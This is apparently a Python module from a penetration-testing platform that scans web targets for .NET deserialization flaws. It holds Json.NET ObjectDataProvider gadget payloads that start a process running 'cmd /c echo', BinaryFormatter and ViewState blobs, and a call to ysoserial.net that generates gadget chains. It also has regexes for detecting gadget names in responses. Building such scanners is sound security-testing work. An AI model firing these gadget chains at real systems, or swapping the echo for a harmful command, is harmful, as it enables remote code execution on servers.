# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/dotnet_deserialization.py
"""
.NET 反序列化漏洞检测引擎（CWE-502）。

检测 .NET 反序列化漏洞，包括：
- BinaryFormatter、LosFormatter、ObjectStateFormatter
- JavaScriptSerializer、DataContractSerializer
- TypeNameHandling.Auto（Newtonsoft.Json）
- ActivitySurrogateSelector、ClaimsPrincipal 等 Gadget

工作方式：
1. 被动检测：扫描响应中是否包含 .NET 反序列化相关特征（ViewState、序列化框架引用等）；
2. 主动检测：对可注入参数发送 .NET 反序列化 Payload，观察错误回显。
"""
import re
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse

from vulnclaw.core.logger import logger
from vulnclaw.config import settings
from vulnclaw.core.utils import async_get, build_attack_url
from vulnclaw.engines.base import BaseEngine


class DotNetDeserializationEngine(BaseEngine):
    name = "dotnet_deserialization"
    description = ".NET 反序列化漏洞检测（CWE-502）：BinaryFormatter / LosFormatter / Json.NET 等"
    enabled = True
    max_payloads = 8

    # v102: PAYLOADS from unified pool (core/data/payload_pool.yaml)
    def __init__(self):
        super().__init__()
        try:
            from vulnclaw.core.payload_pool import PayloadPool
            pooled = PayloadPool.load("dotnet_deserialization")
            if pooled:
                self.PAYLOADS = pooled
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")

    # ---- 2026-11-24 Top5-接线二：ysoserial.net（.NET BinaryFormatter 真载荷维度）----
    # 治理口径：工具 thirdparty/ysoserial_net/ysoserial_net.exe，治目已声明（先声明后落地）；
    # 调用一律走 run_tool（直连 subprocess 守卫口径，不新增 subprocess 发射点）。
    # 二进制缺失 ⇒ 维持手搓 PAYLOADS 特征判定并 DEBUG 说明（本方法回退分支）。
    # 进程内只探测/生成一次（类级缓存）；载荷只进主动探测列表，不新增 findings.append。
    _YSOSERIAL_TOOL = "ysoserial_net"
    _YSOSERIAL_GADGETS: Tuple[Tuple[str, str], ...] = (
        ("TextFormattingRunProperties", "ysoserial.net TextFormattingRunProperties (BinaryFormatter)"),
        ("ObjectDataProvider", "ysoserial.net ObjectDataProvider (BinaryFormatter)"),
    )
    _YSOSERIAL_CACHE: List[Tuple[str, str]] = []
    _YSOSERIAL_PROBED = False

    async def _ysoserial_net_payloads(self) -> List[Tuple[str, str]]:
        """探测 ysoserial.net 并生成 BinaryFormatter 真载荷；缺失/失败回退 []（DEBUG 说明）。"""
        if DotNetDeserializationEngine._YSOSERIAL_PROBED:
            return list(DotNetDeserializationEngine._YSOSERIAL_CACHE)
        DotNetDeserializationEngine._YSOSERIAL_PROBED = True
        payloads: List[Tuple[str, str]] = []
        try:
            from vulnclaw.core.tool_registry import run_tool, tool_available

            if not tool_available(self._YSOSERIAL_TOOL):
                logger.debug(
                    "[DotNetDeserialization] ysoserial.net 未落地（thirdparty/ysoserial_net/ysoserial_net.exe 缺失），"
                    "维持手搓 BinaryFormatter 特征判定")
                return payloads
            for gadget, desc in self._YSOSERIAL_GADGETS:
                try:
                    result = await run_tool(
                        self._YSOSERIAL_TOOL,
                        args=["-g", gadget, "-f", "BinaryFormatter",
                              "-c", "echo deser_test", "-o", "base64"],
                        timeout=60,
                    )
                    text = str((result or {}).get("stdout") or "")
                    lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
                    payload = lines[-1] if lines else ""
                    if payload.startswith("AAEAAAD"):
                        payloads.append((payload, desc))
                    else:
                        logger.debug("[DotNetDeserialization] ysoserial.net %s 输出非 BinaryFormatter 形态，跳过", gadget)
                except Exception as exc:  # noqa: BLE001 - 单 gadget 失败不拖垮维度
                    logger.debug("[DotNetDeserialization] ysoserial.net %s 生成失败: %s", gadget, exc)
            if payloads:
                logger.info("[DotNetDeserialization] ysoserial.net 生成 %d 条 BinaryFormatter 真载荷", len(payloads))
            else:
                logger.debug("[DotNetDeserialization] ysoserial.net 存在但零产出，维持手搓特征判定")
        except Exception as exc:  # noqa: BLE001 - 维度整体失败回退手搓
            logger.debug("[DotNetDeserialization] ysoserial.net 维度不可用: %s", exc)
        DotNetDeserializationEngine._YSOSERIAL_CACHE[:] = payloads
        return list(payloads)

    DOTNET_INDICATORS: List[Tuple[str, str]] = [
        (r'BinaryFormatter', 'BinaryFormatter 反序列化'),
        (r'LosFormatter', 'LosFormatter 反序列化'),
        (r'ObjectStateFormatter', 'ObjectStateFormatter 反序列化'),
        (r'NetDataContractSerializer', 'NetDataContractSerializer 反序列化'),
        (r'DataContractSerializer', 'DataContractSerializer 反序列化'),
        (r'JavaScriptSerializer', 'JavaScriptSerializer 反序列化'),
        (r'SoapFormatter', 'SoapFormatter 反序列化'),
        (r'TypeNameHandling\.Auto', 'Newtonsoft.Json TypeNameHandling.Auto'),
        (r'TypeNameHandling\.Objects', 'Newtonsoft.Json TypeNameHandling.Objects'),
        (r'TypeNameHandling\.All', 'Newtonsoft.Json TypeNameHandling.All'),
        (r'__type\s*[":=]\s*"[A-Za-z_.]+', 'Json.NET $type 反序列化'),
        (r'ActivitySurrogateSelector', 'ActivitySurrogateSelector Gadget'),
        (r'ClaimsPrincipal', 'ClaimsPrincipal Gadget'),
        (r'TextFormattingRunProperties', 'TextFormattingRunProperties Gadget'),
        (r'WindowsIdentity', 'WindowsIdentity Gadget'),
        (r'System\.Windows\.Data\.ObjectDataProvider', 'ObjectDataProvider Gadget'),
        (r'System\.Configuration\.Install\.AssemblyInstaller', 'AssemblyInstaller Gadget'),
        (r'System\.Web\.UI\.LosFormatter', 'LosFormatter WebForms 序列化'),
        (r'__VIEWSTATE', 'ASP.NET ViewState'),
        (r'__EVENTVALIDATION', 'ASP.NET EventValidation'),
        (r'__VIEWSTATEGENERATOR', 'ASP.NET ViewStateGenerator'),
    ]

    PAYLOADS: List[Tuple[str, str]] = [
        (
            '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089","$values":["cmd","/c echo deser_test"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"}}',
            'Json.NET ObjectDataProvider 反序列化'
        ),
        (
            '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList, mscorlib","$values":["cmd","/c echo test"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}',
            'Json.NET ObjectDataProvider 简化版'
        ),
        (
            '{"__type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","ObjectInstance":{"__type":"System.Diagnostics.Process, System","StartInfo":{"__type":"System.Diagnostics.ProcessStartInfo, System","FileName":"cmd","Arguments":"/c echo deser_test"}}}',
            'Json.NET __type 反序列化'
        ),
        (
            '/wEy0gAAAHBTTUVYAQAAAEQAAABTWVNURU0uV0VCLlVJLkxPU0ZPUk1BVEVSLFZlcnNpb249NC4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj1iMDNmNWY3ZjExZDUwYTNhDgAAACFTWVNURU0uV0VCLlVJLiBMb3NGb3JtYXRlcgEAAAAEVGhpcyBpcyBhIHRlc3QgcGF5bG9hZA==',
            'LosFormatter ViewState Payload'
        ),
        (
            'AAEAAAD/////AQAAAAAAAAAEAQAAAClTeXN0ZW0uV2luZG93cy5EYXRhLk9iamVjdERhdGFQcm92aWRlcgEAAAA=',
            'BinaryFormatter ObjectDataProvider 探测'
        ),
        (
            '{"$type":"System.Security.Claims.ClaimsPrincipal, System.Security.Claims","Identities":{"$type":"System.Collections.Generic.List`1[[System.Security.Claims.ClaimsIdentity, System.Security.Claims]], mscorlib","$values":[{"$type":"System.Security.Claims.ClaimsIdentity, System.Security.Claims"}]}}',
            'ClaimsPrincipal Gadget 探测'
        ),
        (
            '{"$type":"System.Activities.Presentation.PropertyEditing.PropertyValue, System.Activities.Presentation","PropertyName":"test"}',
            'ActivitySurrogateSelector Gadget 探测'
        ),
        (
            '{"$type":"Microsoft.VisualStudio.Text.Formatting.TextFormattingRunProperties, Microsoft.VisualStudio.Text.Formatting","ForegroundBrush":"test"}',
            'TextFormattingRunProperties Gadget 探测'
        ),
    ]

    DOTNET_ERROR_SIGS = [
        r'System\.Runtime\.Serialization',
        r'SerializationException',
        r'ObjectDataProvider',
        r'BinaryFormatter',
        r'LosFormatter',
        r'ObjectStateFormatter',
        r'JsonSerializationException',
        r'JsonReaderException',
        r'TypeNameHandling',
        r'__type.*not resolved',
        r'Unable to find assembly',
        r'Cannot resolve type',
        r'Method not found',
        r'PresentationFramework',
        r'mscorlib.*Version',
        r'System\.Diagnostics\.Process',
        r'FormatException.*ViewState',
        r'Invalid viewstate',
        r'Invalid_ViewState',
        r'Exception has been thrown by the target of an invocation',
        r'at System\.',
        r'at Microsoft\.',
    ]


    def _passive_check(self, blob: str, source: str) -> List[Dict]:
        hits = []
        if not blob:
            return hits
        for pattern, desc in self.DOTNET_INDICATORS:
            if re.search(pattern, blob, flags=re.IGNORECASE):
                hits.append({"desc": desc, "source": source})
        return hits

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        import asyncio
        findings: List[Dict] = []
        timeout = settings.timeout
        logger.info(f"[DotNetDeserialization] 检测 .NET 反序列化特征 (CWE-502): {target}")

        parsed = urlparse(target)

        try:
            resp = await async_get(target, session=session, timeout=timeout)
            if isinstance(resp, tuple) and len(resp) >= 2:
                _status, text = resp[0], resp[1] or ""
                headers = resp[2] if len(resp) > 2 else {}
            else:
                _status, text = getattr(resp, 'status', 0), str(resp)
                headers = {}
            headers_str = "\n".join(f"{k}: {v}" for k, v in (headers or {}).items())
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug(f"[DotNetDeserialization] 目标请求失败: {e}")
            return findings

        blob = f"{text}\n{headers_str}"
        hits = await asyncio.to_thread(self._passive_check, blob, "响应/头")

        for key, values in parse_qs_lite(parsed.query).items():
            for v in values:
                hits += await asyncio.to_thread(self._passive_check, v, f"URL 参数 {key}")

        seen = set()
        for hit in hits:
            dedup_key = hit["desc"]
            if dedup_key in seen:
                continue
            seen.add(dedup_key)
            findings.append({
                'url': target,
                'type': f'.NET 反序列化特征-{hit["desc"]}',
                'severity': 'Medium',
                'engine_confidence': '中',
                'evidence': f'在{hit["source"]}中发现 .NET 反序列化特征: {hit["desc"]}',
                'method': 'dotnet_deserialization',
            })
            logger.info(f"[DotNetDeserialization] 被动命中: {hit['desc']} ({hit['source']})")

        params = parse_qs_lite(parsed.query)
        if params:
            from vulnclaw.core.scanner import safe_request
            payloads = list(self.PAYLOADS)
            try:
                # 2026-11-24 Top5-接线二：ysoserial.net 真载荷并入主动探测（缺二进制时为空 ⇒ 手搓集）
                payloads += await self._ysoserial_net_payloads()
            except Exception as exc:  # noqa: BLE001 - 维度失败回退手搓载荷集
                logger.debug("[DotNetDeserialization] ysoserial.net 载荷合并失败: %s", exc)
            for param, values in params.items():
                if not values:
                    continue
                for payload, desc in payloads:
                    try:
                        test_url = build_attack_url(target, param, payload, parsed.query)
                        resp_a = await safe_request(test_url, session, method="GET", timeout=timeout)
                        if resp_a is None:
                            continue
                        resp_text = resp_a[1] if isinstance(resp_a, tuple) else str(resp_a)
                        if not isinstance(resp_text, str):
                            continue
                        # K3: Reflection distortion guard - payload echo (including HTML escaped) is considered a reflection
                        if self._match_error_sig(resp_text, payload):
                            findings.append({
                                'url': test_url,
                                'parameter': param,
                                'payload': payload[:100],
                                'type': f'.NET 反序列化注入-{desc}',
                                'severity': 'High',
                                'engine_confidence': '高',
                                'evidence': f'参数 {param} 注入 {desc} 后出现 .NET 反序列化错误回显',
                                'method': 'dotnet_deserialization',
                            })
                            logger.info(f"[DotNetDeserialization] 主动命中: {param} -> {desc}")
                            break
                    except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                        logger.debug(f"[DotNetDeserialization] Payload 测试失败: {e}")

        logger.info(f"[DotNetDeserialization] 完成，发现 {len(findings)} 个 .NET 反序列化特征")
        return findings

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        timeout = settings.timeout

        from vulnclaw.core.scanner import safe_request
        payloads = list(self.PAYLOADS)
        try:
            # 2026-11-24 Top5-接线二：ysoserial.net 真载荷并入（缺二进制时为空 ⇒ 手搓集）
            payloads += await self._ysoserial_net_payloads()
        except Exception as exc:  # noqa: BLE001 - 维度失败回退手搓载荷集
            logger.debug("[DotNetDeserialization] ysoserial.net 载荷合并失败: %s", exc)
        for payload, desc in payloads:
            try:
                test_url = build_attack_url(url, param, payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=timeout)
                if resp is None:
                    continue
                resp_text = resp[1] if isinstance(resp, tuple) else str(resp)
                if not isinstance(resp_text, str):
                    continue
                # K3: Reflection distortion guard - payload echo (including HTML escaped) is considered a reflection
                if self._match_error_sig(resp_text, payload):
                    return {
                        'url': test_url,
                        'parameter': param,
                        'payload': payload[:100],
                        'type': f'.NET 反序列化注入-{desc}',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f'参数 {param} 注入 {desc} 后出现 .NET 反序列化错误回显',
                        'method': 'dotnet_deserialization',
                    }
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug(f"[DotNetDeserialization] check 失败: {e}")
        return None

    def _match_error_sig(self, resp_text: str, payload: str = '') -> bool:
        # Therefore, the PHP site was reported with .NET deserialization injection High (similar to Log4j Critical, physically impossible false positive)
        # Strip HTML escaping / lowercase forms from the response, only look at the independent output of the server; ② The signature must be
        from urllib.parse import quote, quote_plus, unquote

        def _strip(text: str, pay: str) -> str:
            out = str(text or '')
            quoted, plused = quote(pay, safe=''), quote_plus(pay)
            forms = {pay, quoted, plused, unquote(pay),
                     pay.lower(), quoted.lower(), plused.lower(),
                     unquote(quoted).lower(), unquote(plused).lower(),
                     pay.replace(chr(34), '&quot;'),
                     plused.replace('%22', '&quot;')}
            for f in sorted((x for x in forms if x and len(x) >= 4), key=len, reverse=True):
                out = out.replace(f, '')
            return out

        resid = _strip(resp_text, payload) if payload else str(resp_text or '')
        server_hit = any(
            re.search(sig, resid, re.IGNORECASE)
            and not (payload and re.search(sig, payload, re.IGNORECASE))
            for sig in self.DOTNET_ERROR_SIGS)
        for sig in self.DOTNET_ERROR_SIGS:
            if not re.search(sig, resid, re.IGNORECASE):
                continue
            if not payload:
                return True
            if not re.search(sig, payload, re.IGNORECASE):
                return True
            if server_hit and len(re.findall(sig, resid, re.IGNORECASE)) > len(
                re.findall(sig, payload, re.IGNORECASE)
            ):
                return True
        return False


def parse_qs_lite(qs: str) -> Dict[str, List[str]]:
    from urllib.parse import parse_qs
    if not qs:
        return {}
    return parse_qs(qs, keep_blank_values=True)


__all__ = ['DotNetDeserializationEngine']